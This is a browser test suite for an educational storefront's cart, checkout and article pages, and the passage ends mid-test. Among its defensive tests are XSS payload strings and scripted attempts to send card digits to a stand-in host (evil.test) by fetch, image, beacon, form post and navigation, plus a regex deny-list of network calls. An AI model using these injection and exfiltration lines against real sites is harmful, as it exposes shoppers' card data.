// tests/site.test.js
// Automatic checks for the OTGTech storefront. Run them with:  npm install  then  npm test
// (First time only: npx playwright install chromium)
//
// What this proves, in a real browser (Chromium through Playwright):
//   1. Every page loads with no JavaScript errors, no sideways scroll on a phone, one h1,
//      and the VE disclaimer in the footer.
//   2. Every link, image and script a page points to exists.
//   3. A tampered cart (edited localStorage) can't break the page or inject HTML.
//   4. The Luhn card check gives the right answers.
//   5. The card number rules from the brief: cleared, never saved, nothing sent.
//   6. The checkout Content-Security-Policy blocks what we claim it blocks, and the one
//      thing it can NOT block (navigating away) is written down as a known limit.
//   7. No page has accessibility violations (axe-core, WCAG 2.2 AA).

const test = require("node:test");
const assert = require("node:assert");
const fs = require("node:fs");
const path = require("node:path");
const { chromium } = require("playwright");

const ROOT = path.resolve(__dirname, "..");
const PAGES = ["index", "shop", "how-it-folds", "specs", "about", "contact", "cart", "checkout"];
// Hidden pages: built but not linked from anywhere yet. They get every check the public pages get.
const HIDDEN = ["articles", "article"];
const ALL_PAGES = PAGES.concat(HIDDEN);
const url = (name) => "file://" + path.join(ROOT, name + ".html");
const CARD = "4242 4242 4242 4242";

let browser;
test.before(async () => { browser = await chromium.launch(); });
test.after(async () => { await browser.close(); });

// A new page where Google Fonts are blocked (so tests don't depend on the internet)
// and every other outside request is recorded.
async function newPage(width = 390) {
  const context = await browser.newContext({ viewport: { width, height: 900 } });
  const outside = [];
  await context.route(/^https?:/, (route) => {
    const u = route.request().url();
    if (!/fonts\.(googleapis|gstatic)\.com/.test(u)) outside.push(route.request().resourceType() + " " + u);
    route.abort();
  });
  const page = await context.newPage();
  const errors = [];
  page.on("pageerror", (e) => errors.push(String(e)));
  page.on("console", (m) => { if (m.type() === "error" && !/ERR_FAILED|Failed to load resource/.test(m.text())) errors.push(m.text()); });
  return { page, context, errors, outside };
}

// ---------- 1. Every page ----------
for (const name of ALL_PAGES) {
  test(`${name}.html loads clean on a phone`, async () => {
    const { page, context, errors } = await newPage(390);
    await page.goto(url(name));
    await page.waitForTimeout(300);
    const info = await page.evaluate(() => ({
      overflow: document.documentElement.scrollWidth - document.documentElement.clientWidth,
      h1: document.querySelectorAll("h1").length,
      disclaimer: /educational purposes only/.test(document.body.innerText),
      brokenImages: [...document.images].filter((i) => i.complete && i.naturalWidth === 0).map((i) => i.src)
    }));
    assert.deepStrictEqual(errors, [], "JavaScript errors");
    assert.strictEqual(info.overflow, 0, "page scrolls sideways");
    assert.strictEqual(info.h1, 1, "needs exactly one h1");
    assert.ok(info.disclaimer, "VE disclaimer missing from the footer");
    assert.deepStrictEqual(info.brokenImages, []);
    await context.close();
  });
}

// ---------- 2. Links, images, scripts ----------
test("every local link, image, script and stylesheet exists", () => {
  const missing = [];
  for (const name of ALL_PAGES.concat("404")) {
    const html = fs.readFileSync(path.join(ROOT, name + ".html"), "utf8");
    for (const m of html.matchAll(/(?:href|src|poster)="([^"]+)"/g)) {
      const ref = m[1];
      if (/^(https?:|mailto:|tel:|data:|#)/.test(ref)) continue;
      const file = ref.split("#")[0].split("?")[0].replace(/^\//, "");
      if (file && !fs.existsSync(path.join(ROOT, file))) missing.push(`${name}.html -> ${ref}`);
    }
  }
  assert.deepStrictEqual(missing, []);
});

test("every page has the VE disclaimer text in its source", () => {
  for (const name of ALL_PAGES.concat("404")) {
    const html = fs.readFileSync(path.join(ROOT, name + ".html"), "utf8");
    assert.match(html, /educational purposes only/, name);
  }
});

// ---------- 3. Tampered cart ----------
async function cartWith(page, value) {
  await page.goto(url("shop"));
  await page.evaluate((v) => localStorage.setItem("otgtech-cart", v), value);
}

test("tampered cart: junk, wrong types and fake products are dropped", async () => {
  const { page, context, errors } = await newPage();
  const bad = JSON.stringify([
    { sku: "NOT-A-REAL-SKU", qty: 1 },
    { sku: "PF-LTH-BLK", qty: -5 },
    { sku: "PF-LTH-BLK", qty: "abc" },
    { sku: "PF-LTH-BLK", qty: 1, price: 0.01 },      // a price field must be ignored
    { sku: { toString: 1 }, qty: 1 },
    null, 7, "text"
  ]);
  await cartWith(page, bad);
  await page.goto(url("cart"));
  const text = await page.innerText("main");
  assert.deepStrictEqual(errors, []);
  assert.match(text, /\$399\.00/, "price must come from products.js, not from the saved cart");
  assert.doesNotMatch(text, /\$0\.01/);
  assert.strictEqual(await page.locator("#cart-list > li").count(), 1);
  await context.close();
});

test("tampered cart: not JSON, not an array, and huge carts don't break the page", async () => {
  const { page, context, errors } = await newPage();
  for (const value of ["{not json", '{"a":1}', "null", JSON.stringify(Array.from({ length: 5000 }, (_, i) => ({ sku: "PF-LTH-BLK", qty: 10, note: "n" + i })))]) {
    await cartWith(page, value);
    await page.goto(url("cart"));
    const lines = await page.locator("#cart-list > li").count();
    assert.ok(lines <= 50, "cart is capped at 50 lines, got " + lines);
  }
  assert.deepStrictEqual(errors, []);
  await context.close();
});

test("a cart note with HTML is shown as text and creates no elements", async () => {
  const { page, context } = await newPage();
  const note = '<img src=x onerror="window.__pwned=1"><script>window.__pwned=1</script>';
  await cartWith(page, JSON.stringify([{ sku: "PF-LTH-BLK", qty: 1, note }]));
  for (const name of ["cart", "checkout"]) {
    await page.goto(url(name));
    await page.waitForTimeout(200);
    assert.strictEqual(await page.evaluate(() => window.__pwned), undefined, name + ": script ran");
    assert.strictEqual(await page.locator("main img[src='x']").count(), 0, name + ": img was created");
  }
  await context.close();
});

// ---------- 4. Luhn ----------
test("Luhn check", async () => {
  const { page, context } = await newPage();
  await page.goto(url("checkout"));
  const luhn = (d) => page.evaluate((x) => passesLuhn(x), d);
  assert.strictEqual(await luhn("4242424242424242"), true);
  assert.strictEqual(await luhn("4111111111111111"), true);
  assert.strictEqual(await luhn("378282246310005"), true);     // 15-digit test card
  assert.strictEqual(await luhn("4242424242424243"), false);   // one digit off
  assert.strictEqual(await luhn("4242424242424224"), false);   // two digits swapped
  assert.strictEqual(await luhn("abcd"), false);
  assert.strictEqual(await luhn(""), false);
  assert.strictEqual(await luhn("4242424242424242\n"), false); // a trailing newline must not slip through
  // KNOWN LIMIT: Luhn only catches typos. A string of zeros passes it. That's fine, because it is
  // not meant to prove a card is real. It's here so nobody thinks Luhn is "validation".
  assert.strictEqual(await luhn("0000000000000"), true);
  await context.close();
});

// ---------- 5. The card rules from the brief ----------
async function fillCheckout(page, card = CARD) {
  await page.fill("#ship-name", "Test Person");
  await page.fill("#ship-address", "1 Main St");
  await page.fill("#ship-city", "Bayville");
  await page.fill("#ship-state", "NY");
  await page.fill("#ship-zip", "11709");
  await page.fill("#card-number", card);
  await page.fill("#card-expiry", "12/40");
  await page.fill("#card-cvc", "123");
}

test("checkout: a bad card number is rejected and the order is not placed", async () => {
  const { page, context } = await newPage();
  await cartWith(page, JSON.stringify([{ sku: "PF-LTH-BLK", qty: 1, note: "" }]));
  await page.goto(url("checkout"));
  await fillCheckout(page, "4242 4242 4242 4243");
  await page.click("button[type=submit]");
  assert.ok(await page.locator("#card-number-error").isVisible());
  assert.ok(await page.locator("#confirmation").isHidden());
  assert.match(await page.evaluate(() => localStorage.getItem("otgtech-cart")), /PF-LTH-BLK/, "cart must be kept");
  await context.close();
});

test("checkout: card is cleared, never saved, never logged, never sent", async () => {
  const { page, context, outside } = await newPage();
  const logs = [];
  page.on("console", (m) => logs.push(m.text()));
  await cartWith(page, JSON.stringify([{ sku: "PF-CF-BLK", qty: 2, note: "" }]));
  await page.goto(url("checkout"));
  await fillCheckout(page);
  await page.click("button[type=submit]");
  await page.waitForSelector("#confirmation:not([hidden])");

  for (const id of ["card-number", "card-expiry", "card-cvc"]) {
    assert.strictEqual(await page.inputValue("#" + id), "", id + " not cleared");
  }
  const stored = await page.evaluate(() => JSON.stringify({ ...localStorage }) + JSON.stringify({ ...sessionStorage }) + document.cookie);
  assert.doesNotMatch(stored, /4242/, "card digits in browser storage");
  assert.doesNotMatch(logs.join("\n"), /4242/, "card digits in the console");
  // Only the confirmation: the checkout page itself prints the test card as a hint for visitors.
  assert.doesNotMatch(await page.innerText("#confirmation"), /4242/, "card digits on the confirmation");
  assert.deepStrictEqual(outside, [], "the page made outside requests");
  assert.match(await page.innerText("#confirmation"), /\$998\.00/);
  assert.strictEqual(await page.evaluate(() => localStorage.getItem("otgtech-cart")), "[]", "cart must be emptied");
  await context.close();
});

test("checkout: no field has a name attribute, so nothing could ever be submitted", async () => {
  const { page, context } = await newPage();
  await page.goto(url("checkout"));
  assert.strictEqual(await page.locator("#checkout-form [name]").count(), 0);
  await context.close();
});

// ---------- 6. The Content-Security-Policy ----------
// "leaked" means a request to the attacker's address actually reached the network layer.
async function tryLeak(action) {
  const context = await browser.newContext();
  const leaked = [];
  await context.route(/evil\.test/, (route) => { leaked.push(route.request().resourceType()); route.fulfill({ status: 200, contentType: "text/html", body: "ok" }); });
  await context.route(/fonts\.(googleapis|gstatic)\.com/, (r) => r.abort());
  const page = await context.newPage();
  await page.goto(url("checkout"));
  await page.evaluate(action).catch(() => {});
  await page.waitForTimeout(400);
  await context.close();
  return leaked;
}

test("CSP blocks fetch, images, beacons and form posts on the checkout page", async () => {
  assert.deepStrictEqual(await tryLeak("fetch('https://evil.test/?c=4242').catch(()=>{})"), [], "fetch");
  assert.deepStrictEqual(await tryLeak("new Image().src='https://evil.test/p.png?c=4242'"), [], "image");
  assert.deepStrictEqual(await tryLeak("navigator.sendBeacon('https://evil.test/?c=4242')"), [], "beacon");
  assert.deepStrictEqual(await tryLeak("(()=>{const f=document.createElement('form');f.action='https://evil.test/';f.method='post';document.body.appendChild(f);f.submit()})()"), [], "form");
  assert.deepStrictEqual(await tryLeak("(()=>{const s=document.createElement('script');s.src='https://evil.test/x.js';document.head.appendChild(s)})()"), [], "script");
});

// KNOWN LIMIT. This test passes when the limit is still there. A Content-Security-Policy cannot stop
// the page from navigating to another address, so protection against that is "never write code that does".
// If a future browser gets a way to block it, this test will fail, and that's good news: delete this
// test and add the new policy to checkout.html.
test("KNOWN LIMIT: CSP does not stop the page navigating away", async () => {
  const leaked = await tryLeak("location.href='https://evil.test/?c=4242'");
  assert.deepStrictEqual(leaked, ["document"]);
});

test("checkout.js never navigates, opens windows, or makes requests", () => {
  const code = fs.readFileSync(path.join(ROOT, "js", "checkout.js"), "utf8").replace(/\/\/.*$/gm, "");
  for (const bad of [/location\s*[.=]/, /window\.open/, /fetch\s*\(/, /XMLHttpRequest/, /sendBeacon/, /WebSocket/, /console\./, /localStorage\.setItem/, /sessionStorage/, /innerHTML/]) {
    assert.doesNotMatch(code, bad, String(bad));
  }
});

// ---------- 7. Accessibility ----------
const axeSource = fs.existsSync(path.join(ROOT, "node_modules/axe-core/axe.min.js"))
  ? fs.readFileSync(path.join(ROOT, "node_modules/axe-core/axe.min.js"), "utf8") : null;
for (const name of ALL_PAGES) {
  test(`${name}.html has no accessibility violations (axe, WCAG 2.2 AA)`, { skip: !axeSource && "run npm install first" }, async () => {
    const { page, context } = await newPage(390);
    await page.goto(url(name));
    await page.waitForTimeout(300);
    await page.evaluate(axeSource);
    const result = await page.evaluate(() => axe.run(document, { runOnly: ["wcag2a", "wcag2aa", "wcag21aa", "wcag22aa", "best-practice"] }));
    assert.deepStrictEqual(result.violations.map((v) => v.id + ": " + v.nodes[0].target.join(" ")), []);
    await context.close();
  });
}

// ---------- 8. The hidden Articles pages ----------
test("hidden pages: not linked, not in the sitemap, and told to stay out of search engines", () => {
  const everything = PAGES.concat("404").map((n) => fs.readFileSync(path.join(ROOT, n + ".html"), "utf8")).join("\n")
    + fs.readFileSync(path.join(ROOT, "sitemap.xml"), "utf8") + fs.readFileSync(path.join(ROOT, "robots.txt"), "utf8")
    + fs.readFileSync(path.join(ROOT, "js", "nav.js"), "utf8");
  assert.doesNotMatch(everything, /articles?\.html/i, "something public points at the hidden articles pages");
  for (const name of HIDDEN) {
    assert.match(fs.readFileSync(path.join(ROOT, name + ".html"), "utf8"), /<meta name="robots" content="noindex">/, name);
  }
});

test("articles page: shows the empty message while there are no articles", async () => {
  const { page, context, errors } = await newPage();
  await page.goto(url("articles"));
  assert.ok(await page.locator("#articles-empty").isVisible());
  assert.strictEqual(await page.locator("#article-list > li").count(), 0);
  assert.deepStrictEqual(errors, []);
  await context.close();
});

test("article page: a missing article shows 'not found', not an error", async () => {
  const { page, context, errors } = await newPage();
  await page.goto(url("article") + "?id=does-not-exist");
  assert.match(await page.innerText("#article-view"), /Article not found/);
  await page.goto(url("article") + "?id=<script>window.__pwned=1</script>");
  assert.strictEqual(await page.evaluate(() => window.__pwned), undefined);
  assert.deepStrictEqual(errors, []);
  await context.close();
});

const GOOD = { id: "good-one", title: "Good one", summary: "A summary.", author: "Some Team", date: "2026-12-01",
  body: [{ type: "h", text: "Heading" }, { type: "p", text: "Paragraph." }, { type: "list", items: ["a", "b", ""] }],
  sources: ["A source"], ai: "Claude helped edit." };

test("articles: bad entries are skipped, good ones are sorted newest first", async () => {
  const { page, context } = await newPage();
  await page.goto(url("articles"));
  const ids = await page.evaluate((good) => cleanArticles([
    { ...good, id: "older", date: "2026-11-01" },
    good,
    { ...good, id: "Bad ID" },                                   // capital letters and a space
    { ...good, id: "bad-date", date: "2026-02-31" },             // not a real date
    { ...good, id: "no-title", title: "" },
    { ...good, id: "good-one" },                                 // repeated id: first one wins
    { ...good, id: "bad-image", image: { src: "https://evil.test/x.png", alt: "x" } },
    { ...good, id: "no-alt", image: { src: "images/portafold-hero.jpg", alt: "" } },
    { ...good, id: "traversal", image: { src: "images/../js/cart.js", alt: "x" } },
    null, 7, "text"
  ]).map((a) => a.id), GOOD);
  assert.deepStrictEqual(ids, ["good-one", "older"]);
  await context.close();
});

test("articles: HTML in an article is shown as text and creates nothing", async () => {
  const { page, context } = await newPage();
  await page.goto(url("article"));
  await page.evaluate((good) => {
    const evil = '<img src=x onerror="window.__pwned=1"><script>window.__pwned=1</script>';
    const article = cleanArticle({ ...good, title: evil, author: evil, summary: evil,
      body: [{ type: "p", text: evil }, { type: "h", text: evil }, { type: "list", items: [evil] }], sources: [evil], ai: evil });
    renderArticle(article, document.getElementById("article-view"));
    const list = document.createElement("ul"), empty = document.createElement("p");
    document.body.append(list, empty);
    renderArticleList([article], list, empty);
  }, GOOD);
  await page.waitForTimeout(200);
  assert.strictEqual(await page.evaluate(() => window.__pwned), undefined, "script ran");
  assert.strictEqual(await page.locator("main img[src='x'], body > ul img[src='x']").count(), 0, "an img was created");
  assert.match(await page.innerText("#article-view"), /<img src=x/);
  await context.close();
});

test("articles: a full article draws its heading, body, sources and AI note", async () => {
  const { page, context, errors } = await newPage();
  await page.goto(url("article"));
  await page.evaluate((good) => renderArticle(cleanArticle(good), document.getElementById("article-view")), GOOD);
  const text = await page.innerText("#article-view");
  for (const piece of ["Good one", "Some Team", "Dec 1, 2026", "Heading", "Paragraph.", "Sources", "A source", "AI use: Claude helped edit."]) {
    assert.ok(text.includes(piece), "missing: " + piece);
  }
  assert.strictEqual(await page.locator("#article-view .article-body li").count(), 2, "the empty list item should be dropped");
  assert.deepStrictEqual(errors, []);
  await context.close();
});

// ---------- 9. Fixes from the full-site review (Nov 24) ----------
function fillShipping(page, card = CARD) {
  return fillCheckout(page, card);
}

test("no page scrolls sideways on the smallest phones (320 px)", async () => {
  const wide = [];
  for (const name of ALL_PAGES) {
    const { page, context } = await newPage(320);
    await page.goto(url(name));
    await page.waitForTimeout(200);
    const over = await page.evaluate(() => document.documentElement.scrollWidth - document.documentElement.clientWidth);
    if (over > 0) wide.push(`${name}: ${over}px`);
    await context.close();
  }
  assert.deepStrictEqual(wide, []);
});

test("checkout: an order is never placed against a different cart than the one shown", async () => {
  const { page, context } = await newPage();
  await cartWith(page, JSON.stringify([{ sku: "PF-LTH-BLK", qty: 1, note: "" }]));
  await page.goto(url("checkout"));
  assert.match(await page.innerText("#summary-totals"), /\$399\.00/);
  // another tab changes the cart
  await page.evaluate(() => localStorage.setItem("otgtech-cart", JSON.stringify([{ sku: "PF-LTH-BLK", qty: 1, note: "" }, { sku: "PF-BND-OFF", qty: 3, note: "" }])));
  await fillShipping(page);
  await page.click("button[type=submit]");
  assert.ok(await page.locator("#confirmation").isHidden(), "the order must not be placed yet");
  assert.match(await page.innerText("#checkout-status"), /cart changed/i);
  assert.match(await page.innerText("#summary-totals"), /\$11,196\.00/, "the summary must be redrawn");
  assert.match(await page.evaluate(() => localStorage.getItem("otgtech-cart")), /PF-BND-OFF/, "the cart must be kept");
  await page.click("button[type=submit]");                     // now the customer has seen the real total
  await page.waitForSelector("#confirmation:not([hidden])");
  assert.match(await page.innerText("#confirmation-totals"), /\$11,196\.00/);
  await context.close();
});

test("checkout: emptying the cart elsewhere wipes the card fields", async () => {
  const { page, context } = await newPage();
  await cartWith(page, JSON.stringify([{ sku: "PF-LTH-BLK", qty: 1, note: "" }]));
  await page.goto(url("checkout"));
  await page.fill("#card-number", CARD);
  await page.evaluate(() => { localStorage.setItem("otgtech-cart", "[]"); window.dispatchEvent(new Event("storage")); });
  assert.ok(await page.locator("#checkout-empty").isVisible());
  assert.strictEqual(await page.inputValue("#card-number"), "", "card digits left in the hidden form");
  await context.close();
});

test("cart page: follows the cart when it changes in another tab", async () => {
  const { page, context } = await newPage();
  await cartWith(page, JSON.stringify([{ sku: "PF-LTH-BLK", qty: 2, note: "" }]));
  await page.goto(url("cart"));
  assert.match(await page.innerText("#cart-subtotal"), /\$798\.00/);
  await page.evaluate(() => { localStorage.setItem("otgtech-cart", "[]"); window.dispatchEvent(new Event("storage")); });
  assert.ok(await page.locator("#cart-empty").isVisible());
  assert.strictEqual(await page.locator("#cart-list > li").count(), 0);
  await context.close();
});

test("cart page: changing a quantity keeps keyboard focus, updates the totals, and tells the truth", async () => {
  const { page, context } = await newPage();
  await cartWith(page, JSON.stringify([{ sku: "PF-LTH-BLK", qty: 1, note: "" }]));
  await page.goto(url("cart"));
  const box = page.locator(".qty-input");
  await box.fill("3");
  await box.press("Enter");
  await box.blur();
  await box.focus();
  await box.fill("4");
  await page.keyboard.press("Tab");                            // leaves the box: this is what makes "change" fire
  assert.match(await page.innerText("#cart-subtotal"), /\$1,596\.00/);
  assert.match(await page.innerText(".cart-line-total"), /\$1,596\.00/);
  assert.match(await page.innerText("#cart-status"), /Updated PortaFold Leather Black to 4/);
  assert.ok(await page.evaluate(() => document.activeElement !== document.body), "focus fell back to the page");
  // the cart is emptied elsewhere, then a quantity is edited here: it must not claim success
  await page.evaluate(() => localStorage.setItem("otgtech-cart", "[]"));
  await box.fill("2");
  await page.keyboard.press("Tab");
  assert.doesNotMatch(await page.innerText("#cart-status"), /Updated/);
  assert.match(await page.innerText("#cart-status"), /could not be saved/);
  await context.close();
});

test("every page has a skip link that moves focus to the main content", async () => {
  for (const name of ALL_PAGES) {
    const { page, context } = await newPage(1280);
    await page.goto(url(name));
    await page.keyboard.press("Tab");
    assert.strictEqual(await page.evaluate(() => document.activeElement.className), "skip-link", name + ": the skip link must be first");
    await page.keyboard.press("Enter");
    assert.strictEqual(await page.evaluate(() => document.activeElement.id), "main", name + ": focus must land in main");
    await context.close();
  }
});

test("mobile menu: Escape closes it and returns focus to the Menu button", async () => {
  const { page, context } = await newPage(390);
  await page.goto(url("index"));
  await page.click(".menu-button");
  assert.strictEqual(await page.getAttribute(".menu-button", "aria-expanded"), "true");
  await page.keyboard.press("Escape");
  assert.strictEqual(await page.getAttribute(".menu-button", "aria-expanded"), "false");
  assert.strictEqual(await page.evaluate(() => document.activeElement.className), "menu-button");
  await context.close();
});

test("home slider: not a live region, and it stops while keyboard focus is inside it", async () => {
  const { page, context } = await newPage(1280);
  await page.goto(url("index"));
  assert.strictEqual(await page.locator("[aria-live]").count(), 0, "the slider must not announce every slide");
  await page.focus(".hero-next");
  const before = await page.getAttribute("#hero-cycle", "data-slide");
  await page.waitForTimeout(5600);                             // longer than one slide (4.5 s)
  assert.strictEqual(await page.getAttribute("#hero-cycle", "data-slide"), before, "slides kept moving under keyboard focus");
  await context.close();
});

test("specs: the battery and power budget numbers add up", async () => {
  const { page, context } = await newPage(1280);
  await page.goto(url("specs"));
  const text = await page.innerText("main");
  assert.match(text, /Runtime with everything charging\s+About 1 hour/);
  assert.match(text, /USB ports \(2 USB-C, 1 USB-A\)\s+30 W/);
  assert.match(text, /earbuds 5 W \+ USB ports 30 W = 65 W/);
  await context.close();
});

test("shop: the Office Bundle color note can never be cut off in the cart", async () => {
  const { page, context } = await newPage();
  await page.goto(url("shop"));
  const room = await page.evaluate(() => MAX_NOTE - "Colors: ".length);
  const max = Number(await page.getAttribute("input[name=colors]", "maxlength"));
  assert.ok(max <= room, `maxlength ${max} is more than the ${room} characters the cart keeps`);
  await context.close();
});

test("form fields have a border you can see (3:1 against what is around them)", async () => {
  const { page, context } = await newPage(1280);
  await page.goto(url("checkout"));
  const ratio = await page.evaluate(() => {
    const rgb = (c) => c.match(/\d+/g).slice(0, 3).map(Number);
    const lum = ([r, g, b]) => { const f = (v) => { v /= 255; return v <= 0.03928 ? v / 12.92 : ((v + 0.055) / 1.055) ** 2.4; }; return 0.2126 * f(r) + 0.7152 * f(g) + 0.0722 * f(b); };
    const el = getComputedStyle(document.getElementById("card-number"));
    const parent = getComputedStyle(document.querySelector("#checkout-form fieldset"));
    const edge = lum(rgb(el.borderTopColor));
    return Math.min(...[el.backgroundColor, parent.backgroundColor].map((c) => { const o = lum(rgb(c)); const [hi, lo] = edge > o ? [edge, o] : [o, edge]; return (hi + 0.05) / (lo + 0.05); }));
  });
  assert.ok(ratio >= 3, "border contrast is only " + ratio.toFixed(2) + ":1");
  await context.close();
});

// Back button on the shop page. The browser restores the radio the visitor picked but fires no "change"
// event, so the price, photo and the grayed-out Brown must be set from the radios themselves (shop.js, syncPicker).
test("shop: the page matches the radios after the Back button", async () => {
  const { page, context, errors } = await newPage();
  await page.goto(url("shop"));
  await page.check('input[value="Carbon fiber"]');
  await page.goto(url("about"));
  await page.goBack();
  await page.waitForTimeout(400);
  assert.strictEqual(await page.locator('input[value="Carbon fiber"]').isChecked(), true);
  assert.match(await page.innerText("#product-price"), /\$499\.00/);
  assert.strictEqual(await page.locator('input[value="Brown"]').isDisabled(), true);
  assert.match(await page.getAttribute("#product-image", "src"), /carbon/);
  await page.click('label:has(input[value="Gray"])');          // still works after coming back
  assert.match(await page.getAttribute("#product-image", "src"), /carbon-gray/);
  assert.deepStrictEqual(errors, []);
  await context.close();
});

test("shop: Brown and Carbon fiber never end up picked together", async () => {
  const { page, context, errors } = await newPage();
  await page.goto(url("shop"));
  await page.click('label:has(input[value="Brown"])');
  assert.match(await page.innerText("#product-price"), /\$399\.00/);
  await page.check('input[value="Carbon fiber"]');
  assert.strictEqual(await page.locator('input[value="Black"]').isChecked(), true, "Brown must fall back to Black");
  assert.match(await page.innerText("#product-price"), /\$499\.00/);
  await page.check('input[value="Leather"]');
  assert.strictEqual(await page.locator('input[value="Brown"]').isDisabled(), false, "Brown comes back with Leather");
  assert.deepStrictEqual(errors, []);
  await context.close();
});

// ---------- 10. Return policy ----------
test("every page's footer links to the return policy PDF, and the file is a real PDF", () => {
  for (const name of PAGES.concat("404")) {
    const html = fs.readFileSync(path.join(ROOT, name + ".html"), "utf8");
    assert.match(html, /href="\/?return-policy\.pdf"/, name + ": no return policy link in the footer");
  }
  const bytes = fs.readFileSync(path.join(ROOT, "return-policy.pdf"));
  assert.strictEqual(bytes.subarray(0, 5).toString(), "%PDF-", "return-policy.pdf is not a PDF");
});

// ---------- 11. Redesign (Dec 2026) ----------
test("no page asks another website for anything (the font is our own file now)", async () => {
  for (const name of ALL_PAGES) {
    const context = await browser.newContext({ viewport: { width: 1280, height: 900 } });
    const outside = [];
    await context.route(/^https?:/, (route) => { outside.push(route.request().url()); route.abort(); });
    const page = await context.newPage();
    await page.goto(url(name));
    assert.ok(await page.evaluate(() => document.fonts.load("16px Inter").then((f) => f.length > 0)), name + ": Inter did not load");
    assert.deepStrictEqual(outside, [], name);
    await context.close();
  }
});

test("checkout CSP: a stylesheet or font address can't carry a card number to another site", async () => {
  const context = await browser.newContext();
  const leaked = [];
  await context.route(/^https?:/, (route) => { leaked.push(route.request().url()); route.abort(); });
  const page = await context.newPage();
  await page.goto(url("checkout"));
  await page.evaluate(() => {
    for (const host of ["fonts.googleapis.com", "evil.test"]) {
      const link = document.createElement("link");
      link.rel = "stylesheet";
      link.href = "https://" + host + "/css2?family=C4242424242424242";
      document.head.appendChild(link);
    }
    new FontFace("X", "url(https://fonts.gstatic.com/4242)").load().catch(() => {});
  });
  await page.waitForTimeout(400);
  assert.deepStrictEqual(leaked, []);
  await context.close();
});

test("home fold: scrolling moves through the pictures and the steps", async () => {
  const { page, context, errors } = await newPage(1280);
  await page.goto(url("index"));
  const active = () => page.locator("#fold-steps li.is-active h3").innerText();
  const scrollThrough = async (part) => {
    await page.evaluate((p) => {
      const fold = document.getElementById("fold");
      window.scrollTo(0, fold.offsetTop + (fold.offsetHeight - window.innerHeight) * p);
    }, part);
    await page.waitForTimeout(500);
  };
  await scrollThrough(0.02);
  await page.waitForSelector("#fold-canvas:not([hidden])");
  assert.strictEqual(await active(), "Open");
  await scrollThrough(0.35);
  assert.strictEqual(await active(), "First fold");
  await scrollThrough(0.65);
  assert.strictEqual(await active(), "Second fold");
  await scrollThrough(1);
  assert.strictEqual(await active(), "Strap it");
  assert.deepStrictEqual(errors, []);
  await context.close();
});

test("home fold: with reduced motion it is a normal section with one picture", async () => {
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, reducedMotion: "reduce" });
  const page = await context.newPage();
  await page.goto(url("index"));
  assert.ok(await page.evaluate(() => document.getElementById("fold").offsetHeight < window.innerHeight * 1.5));
  assert.ok(await page.locator("#fold-canvas").isHidden());
  assert.strictEqual(await page.locator("#fold-steps li:visible").count(), 4);
  await context.close();
});

test("every picture the scripts use is really there", () => {
  const names = ["shop.js", "cart-page.js"].map((f) => fs.readFileSync(path.join(ROOT, "js", f), "utf8")).join("\n");
  const files = [...names.matchAll(/images\/products\/[a-z-]+\.webp/g)].map((m) => m[0]);
  for (const m of names.matchAll(/"PF-[A-Z-]+": "([a-z-]+)"/g)) files.push("images/products/" + m[1] + ".webp");
  for (let i = 0; i < 48; i++) files.push("images/fold/" + String(i).padStart(2, "0") + ".webp");
  assert.ok(files.length > 55);
  assert.deepStrictEqual(files.filter((f) => !fs.existsSync(path.join(ROOT, f))), []);
});

// ---------- 12. Look inside: the 3D model on the Specs page ----------

// Run something in the page after scrolling part of the way through the section (0 to 1)
async function scrollInside(page, part) {
  await page.evaluate((p) => {
    const box = document.getElementById("inside");
    window.scrollTo({ top: box.offsetTop + (box.offsetHeight - window.innerHeight) * p, behavior: "instant" });
  }, part);
}

test("look inside: the 3D model loads, and scrolling moves through all 7 steps", async () => {
  // This computer may have no graphics card, so ask Chromium to draw 3D with the processor
  const with3d = await chromium.launch({ args: ["--use-gl=angle", "--use-angle=swiftshader", "--enable-unsafe-swiftshader"] });
  const page = await (await with3d.newContext({ viewport: { width: 900, height: 600 } })).newPage();
  const errors = [];
  page.on("pageerror", (e) => errors.push(e.message));
  await page.goto(url("specs"));
  await scrollInside(page, 0);
  await page.waitForSelector("#inside-picture canvas", { timeout: 30000 });
  for (const [step, name] of ["Closed", "Open", "Leather and felt", "Chargers", "Power and ports", "Battery", "Everything"].entries()) {
    await scrollInside(page, (step + 0.8) / 7);
    await page.waitForFunction((n) => document.querySelector("#inside-steps li.is-active h3").textContent === n, name, { timeout: 10000 });
  }
  // Every part we lift, bend or tag must really be in the model (a new export could rename one)
  const missing = await page.evaluate(() => new Promise((done) => {
    const loader = new THREE.GLTFLoader();
    loader.setMeshoptDecoder(THREE.MeshoptDecoder);
    const bytes = Uint8Array.from(atob(MODEL_GLB), (c) => c.charCodeAt(0));
    loader.parse(bytes.buffer, "", (gltf) => {
      const names = gltf.scene.children.map((part) => part.name);
      const known = new Set(names.concat(names.map((name) => name.replace(/_\d$/, ""))));
      done(Object.keys(LIFTS).concat(TAGS.flat().map((tag) => tag[0])).filter((name) => !known.has(name)));
    });
  }));
  assert.deepStrictEqual(missing, []);

  // The strap: fixed at the back when closed and when open, and it ends up lying on the desk behind the mat
  const strap = await page.evaluate(() => {
    const closed = strapLine(0);
    const halfway = strapLine(0.5);
    const open = strapLine(1);
    return { straight: closed.every((p) => p.turn === 0), roots: [closed[0].y, halfway[0].y, open[0].y], end: open[open.length - 1], lowest: Math.min(...halfway.concat(open).map((p) => p.z)) };
  });
  assert.ok(strap.straight, "the closed strap should not be bent");
  assert.strictEqual(new Set(strap.roots).size, 1, "the strap came off its fixed end");
  assert.ok(strap.end.y > 600 && strap.end.z < 6, "the open strap should lie flat behind the mat");
  assert.ok(strap.lowest > 0, "the strap went through the desk");
  assert.deepStrictEqual(errors, []);
  await with3d.close();
});

test("look inside: with reduced motion it is a still picture and nothing extra is downloaded", async () => {
  const context = await browser.newContext({ viewport: { width: 1280, height: 900 }, reducedMotion: "reduce" });
  const page = await context.newPage();
  const loaded = [];
  page.on("request", (r) => loaded.push(r.url()));
  await page.goto(url("specs"));
  await scrollInside(page, 0.5);
  await page.waitForTimeout(400);
  assert.strictEqual(await page.locator("#inside-steps li p:visible").count(), 7);
  assert.ok(await page.evaluate(() => document.getElementById("inside-still").naturalWidth > 0));
  assert.deepStrictEqual(loaded.filter((u) => /three\.min|model-data/.test(u)), []);
  await context.close();
});

test("look inside: stepSpread is 0 before a step, 1 after it, and never goes backward", async () => {
  const { page, context } = await newPage(1280);
  await page.goto(url("specs"));
  const values = await page.evaluate(() => [-1, 0, 0.19, 0.25, 0.3, 0.35, 0.4, 0.41, 1].map((p) => stepSpread(p, 0.2, 0.4)));
  assert.deepStrictEqual(values.slice(0, 3), [0, 0, 0]);
